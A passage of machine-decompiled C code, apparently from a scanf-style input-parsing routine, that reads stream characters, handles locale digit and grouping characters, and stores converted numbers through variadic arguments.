          plVar21 = (long *)((ulong)uVar11 + *(long *)local_6f8[1]);
          local_598._0_4_ = uVar11 + 8;
        }
        else {
LAB_004272e9:
          plVar21 = plStack_590;
          plStack_590 = plStack_590 + 1;
        }
      }
      *(uint ********)*plVar21 = pppppppuVar42;
    }
    goto LAB_0042246e;
  case 0x4e:
    if ((local_690 & 1) != 0) goto switchD_00423364_caseD_2e;
    if ((local_690 & 8) == 0) {
      local_650 = (uint *******)CONCAT44(local_650._4_4_,0xffffffff);
      goto LAB_0042986b;
    }
LAB_0042a0d1:
    *(int *)(in_FS_OFFSET + (long)pppppppuVar30) = local_6a4;
LAB_00429fe9:
    pppppppuVar41 = local_668;
    ppcVar43 = local_660;
    iVar12 = -1;
    if (local_68c != 0) {
      iVar12 = local_68c;
    }
    goto switchD_00423364_default;
  default:
    goto switchD_00423364_default;
  }
  *(int *)(in_FS_OFFSET + -0x18) = local_6a4;
LAB_00427c90:
  pppppppuVar41 = local_668;
  ppcVar43 = local_660;
  iVar12 = -1;
  if (local_68c != 0) {
    iVar12 = local_68c;
  }
  goto switchD_00423364_default;
LAB_00424126:
  do {
    *(byte *)((long)local_468 + uVar19) = 1;
    bVar8 = *(byte *)pppppppuVar42;
    uVar19 = uVar19 + 1;
  } while ((byte)uVar19 < bVar8);
LAB_004240ee:
  uVar29 = (ulong)bVar8;
  goto joined_r0x004240cd;
code_r0x00425bd0:
  pppppppuVar42 = (uint *******)((long)pppppppuVar42 + 1);
  goto LAB_00425bd4;
LAB_0042ae12:
  local_6a4 = *(int *)(in_FS_OFFSET + -0x18);
  goto LAB_004282e8;
LAB_00424290:
  pppppppuVar41 = (uint *******)((long)pppppppuVar30 + 1);
  uVar15 = (ulong)local_678 & 0xffffffff;
  pppppppuVar39 = (uint *******)local_478._0_8_;
  uVar38 = (uint)local_688;
  goto LAB_00424310;
LAB_00425368:
  uVar16 = local_478._0_8_;
  uVar11 = iVar13 + 0x30;
  if (local_478._0_8_ == local_478._8_8_) {
    local_728 = (uint *******)CONCAT44(local_728._4_4_,uVar14);
    puVar27 = (undefined1 *)local_478._8_8_;
    if ((undefined1 *)local_478._0_8_ == (undefined1 *)0x0) {
      local_6d0 = CONCAT44(local_6d0._4_4_,uVar14);
      local_708 = (undefined8 *)CONCAT44(local_708._4_4_,iVar12 + -1);
      if (iVar12 == 0) {
LAB_004274fe:
        local_728 = (uint *******)CONCAT44(local_728._4_4_,uVar14);
        local_6d0 = CONCAT44(local_6d0._4_4_,uVar14);
        local_708 = (undefined8 *)CONCAT44(local_708._4_4_,iVar12);
      }
    }
    else {
LAB_00425878:
      pppppppuVar39 = local_468;
      local_670 = (uint *******)CONCAT44(local_670._4_4_,uVar14);
      local_650 = (uint *******)CONCAT44(local_650._4_4_,iVar12);
      *(undefined8 *)(puVar34 + -8) = 0x42589f;
      local_688 = pppppppuVar42;
      cVar9 = FUN_0043e330(&local_468);
      uVar14 = SUB84(local_670,0);
      pppppppuVar42 = local_688;
      iVar12 = (uint)local_650;
      if (cVar9 == '\0') {
        local_478 = (undefined1  [16])0x0;
      }
      else {
LAB_004258bb:
        local_478._8_8_ = (byte *)(local_460 + (long)local_468);
        local_478._0_8_ = (byte *)((long)local_468 + ((long)puVar27 - (long)pppppppuVar39) + 1);
        *(byte *)((long)local_468 + ((long)puVar27 - (long)pppppppuVar39)) = (byte)uVar11;
      }
LAB_00425742:
      local_708 = (undefined8 *)CONCAT44(local_708._4_4_,iVar12 - (uint)(0 < iVar12));
LAB_00425751:
      if (uVar11 == 0xffffffff) {
        local_650 = (uint *******)CONCAT44(local_650._4_4_,0xffffffff);
        *(int *)(in_FS_OFFSET + -0x18) = local_6a4;
        uVar38 = (uint)local_708;
        goto LAB_004253f0;
      }
      local_6d0 = CONCAT44(local_6d0._4_4_,uVar14);
    }
  }
  else {
    local_478._0_8_ = (undefined1 *)(local_478._0_8_ + 1);
    *(char *)uVar16 = (char)uVar11;
    if (iVar12 == 0) {
      local_6d0 = CONCAT44(local_6d0._4_4_,uVar14);
      local_708 = (undefined8 *)((ulong)local_708._4_4_ << 0x20);
LAB_0042569b:
      local_728 = (uint *******)CONCAT44(local_728._4_4_,uVar14);
    }
    else {
      local_728 = (uint *******)CONCAT44(local_728._4_4_,uVar14);
      local_708 = (undefined8 *)CONCAT44(local_708._4_4_,iVar12 + -1);
      local_6d0 = CONCAT44(local_6d0._4_4_,uVar14);
    }
  }
LAB_004253b3:
  ppppppuVar17 = pppppppuVar31[1];
  if (ppppppuVar17 < pppppppuVar31[2]) {
    pppppppuVar31[1] = (uint ******)((long)ppppppuVar17 + 1);
    uVar11 = (uint)*(byte *)ppppppuVar17;
  }
  else {
    *(undefined8 *)(puVar34 + -8) = 0x42579c;
    local_650 = pppppppuVar42;
    uVar11 = FUN_00430d40(pppppppuVar31);
    pppppppuVar42 = local_650;
    if (uVar11 == 0xffffffff) {
      local_650 = (uint *******)CONCAT44(local_650._4_4_,0xffffffff);
      local_6a4 = *(int *)(in_FS_OFFSET + -0x18);
      uVar38 = (uint)local_708;
      goto LAB_004253f0;
    }
  }
  pppppppuVar42 = (uint *******)((long)pppppppuVar42 + 1);
  if ((uint)local_708 == 0) goto LAB_004253df;
  goto LAB_00424eec;
LAB_004253df:
  local_650 = (uint *******)CONCAT44(local_650._4_4_,uVar11);
  uVar38 = (uint)local_708;
  goto LAB_004253f0;
LAB_004281d6:
  _local_598 = auVar7;
  lVar40 = (long)plStack_590 + 8;
  if (iVar12 != 1) {
    lVar40 = (long)plStack_590 + 8 + (ulong)(iVar12 - 1) * 8;
  }
  plStack_590 = (long *)lVar40;
  auVar7 = _local_598;
  if (bVar45) goto LAB_004281fc;
  goto LAB_00428204;
LAB_00427f07:
  _local_598 = auVar7;
  lVar40 = (long)plStack_590 + 8;
  if (iVar12 != 1) {
    lVar40 = (long)plStack_590 + 8 + (ulong)(iVar12 - 1) * 8;
  }
  plStack_590 = (long *)lVar40;
  auVar7 = _local_598;
  if (bVar45) goto LAB_00427f2d;
  goto LAB_00427f35;
LAB_00427b32:
  _local_598 = auVar7;
  lVar40 = (long)plStack_590 + 8;
  if (iVar12 != 1) {
    lVar40 = (long)plStack_590 + 8 + (ulong)(iVar12 - 1) * 8;
  }
  plStack_590 = (long *)lVar40;
  auVar7 = _local_598;
  if (bVar45) goto LAB_00427b58;
  goto LAB_00427b60;
LAB_00425e62:
  lVar40 = (long)plStack_590 + 8;
  if (iVar12 != 1) {
    lVar40 = (long)plStack_590 + 8 + (ulong)(iVar12 - 1) * 8;
  }
  plStack_590 = (long *)lVar40;
  if (!bVar45) goto LAB_00426ea2;
  local_598._0_4_ = uVar38;
  goto LAB_00425e92;
code_r0x004269b1:
  local_670 = (uint *******)CONCAT44(local_670._4_4_,iVar12);
  local_650 = (uint *******)CONCAT44(local_650._4_4_,0xffffffff);
  local_6a4 = *(int *)(in_FS_OFFSET + -0x18);
  pppppppuVar30 = (uint *******)local_478._0_8_;
  cVar9 = (byte)local_678;
LAB_0042369e:
  if (pppppppuVar30 != (uint *******)0x0) {
    if ((local_690 & 0xc00) != 0x400) goto LAB_004236c2;
    uVar15 = (long)pppppppuVar30 - (long)local_468;
    if ((uVar15 == local_6d0) || (((ulong)local_6b0 & 1) != 0)) {
      *(undefined8 *)(puVar34 + -8) = 0x4243eb;
      lVar40 = FUN_0045bf30("to_inpunct");
      if (lVar40 != 0) {
        if ((uint)local_650 == -1) {
          *(int *)(in_FS_OFFSET + -0x18) = local_6a4;
        }
        else {
          ppppppuVar17 = pppppppuVar31[1];
          if (ppppppuVar17 < pppppppuVar31[2]) {
            pppppppuVar31[1] = (uint ******)((long)ppppppuVar17 + 1);
            local_650 = (uint *******)CONCAT44(local_650._4_4_,(uint)*(byte *)ppppppuVar17);
          }
          else {
            *(undefined8 *)(puVar34 + -8) = 0x428e65;
            iVar12 = FUN_00430d40(pppppppuVar31);
            local_650 = (uint *******)CONCAT44(local_650._4_4_,iVar12);
            if (iVar12 == -1) {
              local_6a4 = *(int *)(in_FS_OFFSET + -0x18);
              goto LAB_00424427;
            }
          }
          pppppppuVar42 = (uint *******)((long)pppppppuVar42 + 1);
        }
LAB_00424427:
        *(undefined8 *)(puVar34 + -8) = 0x424434;
        uVar14 = FUN_0045bfc0(0x2e,lVar40);
        local_678 = local_5e8;
        local_728 = local_48d;
        local_5e8[0] = (uint ******)0x0;
        local_718 = (uint *******)
                    CONCAT71(local_718._1_7_,local_478._0_8_ - (long)local_468 == local_6d0);
        *(undefined8 *)(puVar34 + -8) = 0x424480;
        lVar26 = FUN_00455fe0(local_728,uVar14);
        pppppppuVar30 = (uint *******)local_478._0_8_;
        if (lVar26 == -1) {
          *(undefined8 *)(puVar34 + -8) = 0x428e96;
          uVar15 = thunk_FUN_0043ec50(local_710);
          if (0x10 < uVar15) goto LAB_004244d0;
          pbVar18 = local_710;
          pppppppuVar39 = local_728;
          for (uVar29 = (ulong)((int)uVar15 + 1); uVar29 != 0; uVar29 = uVar29 - 1) {
            *(byte *)pppppppuVar39 = *pbVar18;
            pbVar18 = pbVar18 + (ulong)bVar46 * -2 + 1;
            pppppppuVar39 = (uint *******)((long)pppppppuVar39 + (ulong)bVar46 * -2 + 1);
          }
          local_718 = (uint *******)
                      CONCAT71(local_718._1_7_,
                               (byte)local_718 |
                               (long)pppppppuVar30 - (long)local_468 == uVar15 + local_6d0);
        }
        else {
          *(undefined1 *)((long)local_48d + lVar26) = 0;
          *(undefined8 *)(puVar34 + -8) = 0x4244a5;
          lVar26 = thunk_FUN_0043ec50(local_710);
          if (lVar26 + local_6d0 == (long)pppppppuVar30 - (long)local_468) {
            *(undefined8 *)(puVar34 + -8) = 0x4289bb;
            iVar12 = thunk_FUN_0043eb60(local_710,local_728);
            if (iVar12 == 0) goto LAB_004289c3;
          }
        }
        if ((byte)local_718 != '\0') {
LAB_004289c3:
          local_728 = local_548;
          pppppppuVar39 = (uint *******)0x0;
          while (pbVar18 = (byte *)((long)local_728 + (long)pppppppuVar39 * 0x11),
                pppppppuVar39 != (uint *******)0xa) {
            *(undefined8 *)(puVar34 + -8) = 0x4289fe;
            local_718 = pppppppuVar39;
            uVar14 = FUN_0045bfc0((int)pppppppuVar39 + 0x30,lVar40);
            *local_678 = (uint ******)0x0;
            *(undefined8 *)(puVar34 + -8) = 0x428a18;
            lVar26 = FUN_00455fe0(pbVar18,uVar14,local_678);
            if (lVar26 == -1) goto LAB_004244c9;
            pppppppuVar39 = (uint *******)((long)local_718 + 1);
            *(undefined1 *)((long)local_548 + lVar26 + (long)(int)local_718 * 0x11) = 0;
          }
          local_718 = (uint *******)CONCAT71(local_718._1_7_,(byte)local_690 >> 7);
          *(undefined8 *)(puVar34 + -8) = 0x428cc2;
          iVar12 = FUN_0045bfc0(0x2c);
          local_5e8[0] = (uint ******)0x0;
          local_578._8_4_ = iVar12;
          *(undefined8 *)(puVar34 + -8) = 0x428ce4;
          lVar40 = FUN_00455fe0(pbVar18,iVar12,local_678);
          if (lVar40 == -1) {
            if ((iVar12 != 0) && ((byte)local_718 != '\0')) {
              *(undefined8 *)(puVar34 + -8) = 0x4290c2;
              uVar15 = thunk_FUN_0043ec50(local_6c0);
              if (uVar15 < 0x11) {
                pppppppuVar39 = local_6c0;
                pbVar18 = local_49e;
                for (uVar15 = (ulong)((int)uVar15 + 1); uVar15 != 0; uVar15 = uVar15 - 1) {
                  *pbVar18 = *(byte *)pppppppuVar39;
                  pppppppuVar39 = (uint *******)((long)pppppppuVar39 + (ulong)bVar46 * -2 + 1);
                  pbVar18 = pbVar18 + (ulong)bVar46 * -2 + 1;
                }
              }
            }
          }
          else {
            local_49e[lVar40] = 0;
          }
          local_678 = (uint *******)CONCAT71(local_678._1_7_,cVar9);
          uVar15 = (ulong)local_6b0 & 0xff;
          iVar12 = (uint)local_670;
          uVar11 = (uint)local_650;
          local_670 = pppppppuVar42;
LAB_00428d19:
          uVar16 = local_478._0_8_;
          if ((char *)local_478._0_8_ != (char *)0x0) {
            if ((byte)local_678 == '\0') {
              if (((char)local_688 == '\0') ||
                 ((byte)local_6b8 != *(char *)(local_680[0xe] + (ulong)(uVar11 & 0xff) * 4)))
              goto LAB_00428d46;
              if (local_478._8_8_ == local_478._0_8_) {
                *(undefined8 *)(puVar34 + -8) = 0x4290f3;
                FUN_004221c0(local_478,(int)(char)(byte)local_6b8);
              }
              else {
                local_478._0_8_ = (char *)(local_478._0_8_ + 1);
                *(byte *)uVar16 = (byte)local_6b8;
              }
              uVar15 = (ulong)local_688 & 0xff;
              local_678 = (uint *******)CONCAT71(local_678._1_7_,(char)local_688);
              goto LAB_0042906a;
            }
            if ((*(char *)(local_478._0_8_ + -1) != (byte)local_6b8) ||
               ((uVar11 - 0x2b & 0xfffffffd) != 0)) {
LAB_00428d46:
              local_730 = (uint ******)CONCAT44(local_730._4_4_,iVar12);
              local_720 = 0x7fffffff;
              if (-1 < iVar12) {
                local_720 = iVar12;
              }
              local_6b0 = (uint *******)CONCAT71(local_6b0._1_7_,(char)uVar15);
              local_650 = (uint *******)((ulong)local_650 & 0xffffffff00000000);
              pppppppuVar42 = local_670;
              pppppppuVar39 = local_728;
              do {
                local_670 = (uint *******)((long)pppppppuVar42 - (long)pppppppuVar39);
                pppppppuVar41 = pppppppuVar39;
                iVar12 = local_720;
                while (pppppppuVar42 = (uint *******)((long)pppppppuVar41 + (long)local_670),
                      *(byte *)pppppppuVar41 == uVar11) {
                  pppppppuVar41 = (uint *******)((long)pppppppuVar41 + 1);
                  if (*(byte *)pppppppuVar41 == 0) goto LAB_004290f8;
                  if (iVar12 == 0) {
                    uVar11 = 0xffffffff;
                    break;
                  }
                  ppppppuVar17 = pppppppuVar31[1];
                  if (ppppppuVar17 < pppppppuVar31[2]) {
                    pppppppuVar31[1] = (uint ******)((long)ppppppuVar17 + 1);
                    uVar11 = (uint)*(byte *)ppppppuVar17;
                  }
                  else {
                    *(undefined8 *)(puVar34 + -8) = 0x428de4;
                    uVar11 = FUN_00430d40(pppppppuVar31);
                    if (uVar11 == 0xffffffff) {
                      local_6a4 = *(int *)(in_FS_OFFSET + -0x18);
                      break;
                    }
                  }
                  iVar12 = iVar12 + -1;
                }
                if (*(byte *)pppppppuVar41 == 0) goto LAB_004290f8;
                if (pppppppuVar39 < pppppppuVar41) {
                  pppppppuVar30 = pppppppuVar41;
                  if (uVar11 != 0xffffffff) {
                    pppppppuVar42 = (uint *******)((long)pppppppuVar42 + -1);
                    *(undefined8 *)(puVar34 + -8) = 0x428fd7;
                    FUN_00431cd0(pppppppuVar31,uVar11 & 0xff);
                  }
                  while (pppppppuVar30 = (uint *******)((long)pppppppuVar30 + -1),
                        pppppppuVar39 != pppppppuVar30) {
                    bVar8 = *(byte *)pppppppuVar30;
                    *(undefined8 *)(puVar34 + -8) = 0x428fe9;
                    FUN_00431cd0(pppppppuVar31,bVar8);
                  }
                  uVar11 = (uint)*(byte *)pppppppuVar39;
                  pppppppuVar42 =
                       (uint *******)
                       ((byte *)((long)pppppppuVar42 + (1 - (long)pppppppuVar41)) +
                       (long)pppppppuVar39);
                }
                iVar12 = (uint)local_650 + 1;
                local_650 = (uint *******)CONCAT44(local_650._4_4_,iVar12);
                pppppppuVar39 = (uint *******)((long)pppppppuVar39 + 0x11);
                if (iVar12 == 0xc) {
                  local_650 = (uint *******)CONCAT44(local_650._4_4_,uVar11);
                  goto LAB_00428e31;
                }
              } while( true );
            }
            if (local_478._8_8_ == local_478._0_8_) {
              *(undefined8 *)(puVar34 + -8) = 0x428fbe;
              FUN_004221c0(local_478,uVar11);
            }
            else {
              local_478._0_8_ = (char *)(local_478._0_8_ + 1);
              *(char *)uVar16 = (char)uVar11;
            }
            if (iVar12 == 0) goto LAB_00428f95;
            goto LAB_00428f2c;
          }
          goto LAB_004244ea;
        }
      }
LAB_004244c9:
      pppppppuVar30 = (uint *******)local_478._0_8_;
      goto LAB_004244d0;
    }
    goto LAB_004236d6;
  }
  goto LAB_004244ea;
LAB_004290f8:
  uVar15 = (ulong)local_6b0 & 0xff;
  if ((int)local_730 < 1) {
    iVar12 = (int)local_730;
  }
  local_670 = pppppppuVar42;
  if ((int)(uint)local_650 < 10) {
    uVar16 = local_478._0_8_;
    if (local_478._0_8_ == local_478._8_8_) {
      *(undefined8 *)(puVar34 + -8) = 0x429163;
      FUN_004221c0(local_478,(uint)local_650 + 0x30 & 0xff);
      local_688 = (uint *******)CONCAT71(local_688._1_7_,1);
    }
    else {
      local_688 = (uint *******)CONCAT71(local_688._1_7_,1);
      local_478._0_8_ = (undefined1 *)(local_478._0_8_ + 1);
      *(char *)uVar16 = (char)((uint)local_650 + 0x30);
    }
  }
  else if (((uint)local_650 == 0xb) && (pbVar18 = local_710, ((ulong)local_6b0 & 1) == 0)) {
    for (; bVar8 = *pbVar18, bVar8 != 0; pbVar18 = pbVar18 + 1) {
      uVar16 = local_478._0_8_;
      if (local_478._0_8_ == local_478._8_8_) {
        *(undefined8 *)(puVar34 + -8) = 0x4292a3;
        FUN_004221c0(local_478,(int)(char)bVar8);
      }
      else {
        local_478._0_8_ = (byte *)(local_478._0_8_ + 1);
        *(byte *)uVar16 = bVar8;
      }
    }
    uVar15 = 1;
  }
  else {
    if ((((byte)local_718 & ((byte)local_6b0 ^ 1)) == 0) ||
       (pppppppuVar39 = local_6c0, (uint)local_650 != 10)) {
      local_650 = (uint *******)CONCAT44(local_650._4_4_,uVar11);
LAB_00428e31:
      if ((uint)local_650 == -1) goto LAB_004244c9;
      *(undefined8 *)(puVar34 + -8) = 0x428e51;
      FUN_00431cd0(pppppppuVar31,(ulong)local_650 & 0xff);
      pppppppuVar30 = (uint *******)local_478._0_8_;
      pppppppuVar42 = (uint *******)((long)pppppppuVar42 + -1);
      goto LAB_004244d0;
    }
    while( true ) {
      bVar8 = *(byte *)pppppppuVar39;
      uVar15 = (ulong)bVar8;
      if (bVar8 == 0) break;
      uVar16 = local_478._0_8_;
      if (local_478._0_8_ == local_478._8_8_) {
        *(undefined8 *)(puVar34 + -8) = 0x42963e;
        FUN_004221c0(local_478,(int)(char)bVar8);
      }
      else {
        local_478._0_8_ = (byte *)(local_478._0_8_ + 1);
        *(byte *)uVar16 = bVar8;
      }
      pppppppuVar39 = (uint *******)((long)pppppppuVar39 + 1);
    }
  }
LAB_0042906a:
  if (iVar12 == 0) {
LAB_00428f95:
    local_650 = (uint *******)CONCAT44(local_650._4_4_,uVar11);
    pppppppuVar30 = (uint *******)local_478._0_8_;
    pppppppuVar42 = local_670;
    goto LAB_004244d0;
  }
  if (uVar11 == 0xffffffff) {
    local_650 = (uint *******)CONCAT44(local_650._4_4_,0xffffffff);
    *(int *)(in_FS_OFFSET + -0x18) = local_6a4;
    pppppppuVar42 = local_670;
    goto LAB_004244c9;
  }
LAB_00428f2c:
  ppppppuVar17 = pppppppuVar31[1];
  if (ppppppuVar17 < pppppppuVar31[2]) {
    pppppppuVar31[1] = (uint ******)((long)ppppppuVar17 + 1);
    uVar11 = (uint)*(byte *)ppppppuVar17;
  }
  else {
    *(undefined8 *)(puVar34 + -8) = 0x428f63;
    uVar11 = FUN_00430d40(pppppppuVar31);
    if (uVar11 == 0xffffffff) goto code_r0x00428f6b;
  }
  local_670 = (uint *******)((long)local_670 + 1);
  if (0 < iVar12) {
    iVar12 = iVar12 + -1;
  }
  goto LAB_00428d19;
code_r0x00428f6b:
  local_650 = (uint *******)CONCAT44(local_650._4_4_,0xffffffff);
  local_6a4 = *(int *)(in_FS_OFFSET + -0x18);
  pppppppuVar30 = (uint *******)local_478._0_8_;
  pppppppuVar42 = local_670;
LAB_004244d0:
  if (pppppppuVar30 == (uint *******)0x0) goto LAB_004244ea;
LAB_004236c2:
  uVar15 = (long)pppppppuVar30 - (long)local_468;
  pppppppuVar41 = local_668;
  ppcVar43 = local_660;
  iVar12 = local_68c;
  if (uVar15 == local_6d0) goto switchD_00423364_default;
LAB_004236d6:
  pppppppuVar41 = local_668;
  ppcVar43 = local_660;
  iVar12 = local_68c;
  if ((((int)local_6f0 != 0) && ((long)(char)((char)local_708 + '\x02') == uVar15)) ||
     ((char)local_688 == '\0')) goto switchD_00423364_default;
LAB_004236f1:
  if ((uint *******)local_478._8_8_ == pppppppuVar30) {
    *(undefined8 *)(puVar34 + -8) = 0x4286cb;
    FUN_004221c0(local_478,0);
  }
  else {
    local_478._0_8_ = (byte *)((long)pppppppuVar30 + 1);
    *(byte *)pppppppuVar30 = 0;
  }
  if (local_478._0_8_ == 0) goto LAB_004244ea;
  uVar11 = local_690 & 8;
  if ((local_690 & 2) == 0) {
    if ((local_690 & 3) == 0) {
      *(undefined8 *)(puVar34 + -8) = 0x428366;
      uVar14 = FUN_00487f40(local_468,&local_640,local_690 & 0x80);
      pppppppuVar41 = local_668;
      ppcVar43 = local_660;
      iVar12 = local_68c;
      if (uVar11 == 0) {
        if (local_640 == local_468) goto switchD_00423364_default;
        if (local_6a8 == 0) {
          if ((uint)local_600 < 0x30) {
            uVar15 = local_600 & 0xffffffff;
            local_600 = CONCAT44(local_600._4_4_,(uint)local_600 + 8);
            plVar21 = (long *)(uVar15 + local_5f0);
          }
          else {
            plVar21 = plStack_5f8;
            plStack_5f8 = plStack_5f8 + 1;
          }
          puVar23 = (undefined4 *)*plVar21;
        }
        else {
          uVar15 = *(ulong *)*local_6f8;
          local_588._0_8_ = *(long *)local_6f8[1];
          local_598._0_4_ = (undefined4)uVar15;
          uVar11 = local_598._0_4_;
          iVar13 = local_6a8 - 1;
          _local_598 = *local_6f8;
          if (iVar13 != 0) {
            uVar29 = uVar15 & 0xffffffff;
            bVar45 = false;
            do {
              uVar38 = (uint)uVar29;
              if (0x2f < uVar38) {
                plStack_590 = (long *)(*(long *)(*local_6f8 + 8) + 8);
                if (iVar13 - 1U != 0) {
                  plStack_590 = (long *)((long)plStack_590 + (ulong)(iVar13 - 1U) * 8);
                }
                local_598 = (undefined1  [8])uVar15;
                if (!bVar45) goto LAB_0042853c;
                break;
              }
              uVar29 = (ulong)(uVar38 + 8);
              bVar45 = true;
              iVar13 = iVar13 + -1;
              uVar38 = uVar38 + 8;
            } while (iVar13 != 0);
            uVar11 = uVar38;
            local_598._0_4_ = uVar11;
          }
LAB_0042853c:
          if (uVar11 < 0x30) {
            plVar21 = (long *)((ulong)uVar11 + *(long *)local_6f8[1]);
            local_598._0_4_ = uVar11 + 8;
          }
          else {
            plVar21 = plStack_590;
            plStack_590 = plStack_590 + 1;
          }
          puVar23 = (undefined4 *)*plVar21;
        }
        *puVar23 = uVar14;
        if (local_468 == local_640) goto switchD_00423364_default;
        goto LAB_004283c4;
      }
      pppppppuVar30 = local_658;
      if (local_640 == local_468) goto switchD_00423364_default;
    }
    else {
LAB_00428227:
      *(undefined8 *)(puVar34 + -8) = 0x428233;
      uVar16 = FUN_004849a0();
      pppppppuVar41 = local_668;
      ppcVar43 = local_660;
      iVar12 = local_68c;
      if (uVar11 == 0) {
        if (local_640 == local_468) goto switchD_00423364_default;
        if (local_6a8 == 0) {
          if ((uint)local_600 < 0x30) {
            uVar15 = local_600 & 0xffffffff;
            local_600 = CONCAT44(local_600._4_4_,(uint)local_600 + 8);
            plVar21 = (long *)(uVar15 + local_5f0);
          }
          else {
            plVar21 = plStack_5f8;
            plStack_5f8 = plStack_5f8 + 1;
          }
          puVar24 = (undefined8 *)*plVar21;
        }
        else {
          uVar15 = *(ulong *)*local_6f8;
          local_588._0_8_ = *(long *)local_6f8[1];
          local_598._0_4_ = (undefined4)uVar15;
          uVar11 = local_598._0_4_;
          iVar13 = local_6a8 - 1;
          _local_598 = *local_6f8;
          if (iVar13 != 0) {
            uVar29 = uVar15 & 0xffffffff;
            bVar45 = false;
            do {
              uVar38 = (uint)uVar29;
              if (0x2f < uVar38) {
                plStack_590 = (long *)(*(long *)(*local_6f8 + 8) + 8);
                if (iVar13 - 1U != 0) {
                  plStack_590 = (long *)((long)plStack_590 + (ulong)(iVar13 - 1U) * 8);
                }
                local_598 = (undefined1  [8])uVar15;
                if (!bVar45) goto LAB_00428c07;
                break;
              }
              uVar29 = (ulong)(uVar38 + 8);
              bVar45 = true;
              iVar13 = iVar13 + -1;
              uVar38 = uVar38 + 8;
            } while (iVar13 != 0);
            uVar11 = uVar38;
            local_598._0_4_ = uVar11;
          }
LAB_00428c07:
          if (uVar11 < 0x30) {
            plVar21 = (long *)((ulong)uVar11 + *(long *)local_6f8[1]);
            local_598._0_4_ = uVar11 + 8;
          }
          else {
            plVar21 = plStack_590;
            plStack_590 = plStack_590 + 1;
          }
          puVar24 = (undefined8 *)*plVar21;
        }
        *puVar24 = uVar16;
        if (local_468 == local_640) goto switchD_00423364_default;
LAB_004283c4:
        local_68c = local_68c + 1;
        uVar15 = 0;
        goto LAB_00422471;
      }
      pppppppuVar30 = local_658;
      if (local_640 == local_468) goto switchD_00423364_default;
    }
  }
  else if ((local_71c & 8) == 0) {
    if ((local_71c & 1) != 0) goto LAB_00428227;
    *(undefined8 *)(puVar34 + -8) = 0x423764;
    FUN_0048b6c0();
    pppppppuVar41 = local_668;
    ppcVar43 = local_660;
    iVar12 = local_68c;
    if (uVar11 == 0) {
      if (local_640 == local_468) goto switchD_00423364_default;
      if (local_6a8 == 0) {
        if ((uint)local_600 < 0x30) {
          uVar15 = local_600 & 0xffffffff;
          local_600 = CONCAT44(local_600._4_4_,(uint)local_600 + 8);
          plVar21 = (long *)(uVar15 + local_5f0);
        }
        else {
          plVar21 = plStack_5f8;
          plStack_5f8 = plStack_5f8 + 1;
        }
        pVar25 = (unkbyte10 *)*plVar21;
      }
      else {
        uVar15 = *(ulong *)*local_6f8;
        local_588._0_8_ = *(long *)local_6f8[1];
        local_598._0_4_ = (undefined4)uVar15;
        uVar11 = local_598._0_4_;
        iVar13 = local_6a8 - 1;
        _local_598 = *local_6f8;
        if (iVar13 != 0) {
          uVar29 = uVar15 & 0xffffffff;
          bVar45 = false;
          do {
            uVar38 = (uint)uVar29;
            if (0x2f < uVar38) {
              plStack_590 = (long *)(*(long *)(*local_6f8 + 8) + 8);
              if (iVar13 - 1U != 0) {
                plStack_590 = (long *)((long)plStack_590 + (ulong)(iVar13 - 1U) * 8);
              }
              local_598 = (undefined1  [8])uVar15;
              if (!bVar45) goto LAB_0042942d;
              break;
            }
            uVar29 = (ulong)(uVar38 + 8);
            bVar45 = true;
            iVar13 = iVar13 + -1;
            uVar38 = uVar38 + 8;
          } while (iVar13 != 0);
          uVar11 = uVar38;
          local_598._0_4_ = uVar11;
        }
LAB_0042942d:
        if (uVar11 < 0x30) {
          plVar21 = (long *)((ulong)uVar11 + *(long *)local_6f8[1]);
          local_598._0_4_ = uVar11 + 8;
        }
        else {
          plVar21 = plStack_590;
          plStack_590 = plStack_590 + 1;
        }
        pVar25 = (unkbyte10 *)*plVar21;
      }
      *pVar25 = in_ST0;
      in_ST0 = in_ST1;
      in_ST1 = in_ST2;
      in_ST2 = in_ST3;
      in_ST3 = in_ST4;
      in_ST4 = in_ST5;
      in_ST5 = in_ST6;
      in_ST6 = in_ST7;
      if (local_468 == local_640) goto switchD_00423364_default;
      goto LAB_004283c4;
    }
    in_ST0 = in_ST1;
    in_ST1 = in_ST2;
    in_ST2 = in_ST3;
    in_ST3 = in_ST4;
    in_ST4 = in_ST5;
    in_ST5 = in_ST6;
    in_ST6 = in_ST7;
    pppppppuVar30 = local_658;
    if (local_640 == local_468) goto switchD_00423364_default;
  }
  else {
    *(undefined8 *)(puVar34 + -8) = 0x4286dc;
    uVar16 = FUN_004909e0();
    pppppppuVar41 = local_668;
    ppcVar43 = local_660;
    iVar12 = local_68c;
    if (uVar11 == 0) {
      if (local_640 == local_468) goto switchD_00423364_default;
      if (local_6a8 == 0) {
        if ((uint)local_600 < 0x30) {
          uVar15 = local_600 & 0xffffffff;
          local_600 = CONCAT44(local_600._4_4_,(uint)local_600 + 8);
          plVar21 = (long *)(uVar15 + local_5f0);
        }
        else {
          plVar21 = plStack_5f8;
          plStack_5f8 = plStack_5f8 + 1;
        }
        puVar24 = (undefined8 *)*plVar21;
      }
      else {
        uVar15 = *(ulong *)*local_6f8;
        local_588._0_8_ = *(long *)local_6f8[1];
        local_598._0_4_ = (undefined4)uVar15;
        uVar11 = local_598._0_4_;
        iVar13 = local_6a8 - 1;
        _local_598 = *local_6f8;
        if (iVar13 != 0) {
          uVar29 = uVar15 & 0xffffffff;
          bVar45 = false;
          do {
            uVar38 = (uint)uVar29;
            if (0x2f < uVar38) {
              plStack_590 = (long *)(*(long *)(*local_6f8 + 8) + 8);
              if (iVar13 - 1U != 0) {
                plStack_590 = (long *)((long)plStack_590 + (ulong)(iVar13 - 1U) * 8);
              }
              local_598 = (undefined1  [8])uVar15;
              if (!bVar45) goto LAB_004288a5;
              break;
            }
            uVar29 = (ulong)(uVar38 + 8);
            bVar45 = true;
            iVar13 = iVar13 + -1;
            uVar38 = uVar38 + 8;
          } while (iVar13 != 0);
          uVar11 = uVar38;
          local_598._0_4_ = uVar11;
        }
LAB_004288a5:
        if (uVar11 < 0x30) {
          plVar21 = (long *)((ulong)uVar11 + *(long *)local_6f8[1]);
          local_598._0_4_ = uVar11 + 8;
        }
        else {
          plVar21 = plStack_590;
          plStack_590 = plStack_590 + 1;
        }
        puVar24 = (undefined8 *)*plVar21;
      }
      *puVar24 = uVar16;
      puVar24[1] = extraout_XMM0_Qb;
      if (local_468 == local_640) goto switchD_00423364_default;
      goto LAB_004283c4;
    }
    pppppppuVar30 = local_658;
    if (local_640 == local_468) goto switchD_00423364_default;
  }
  goto LAB_0042246e;
LAB_00422bde:
  pppppppuVar41 = local_668;
  ppcVar43 = local_660;
  iVar12 = local_68c;
  if (local_68c == 0) {
    local_68c = -1;
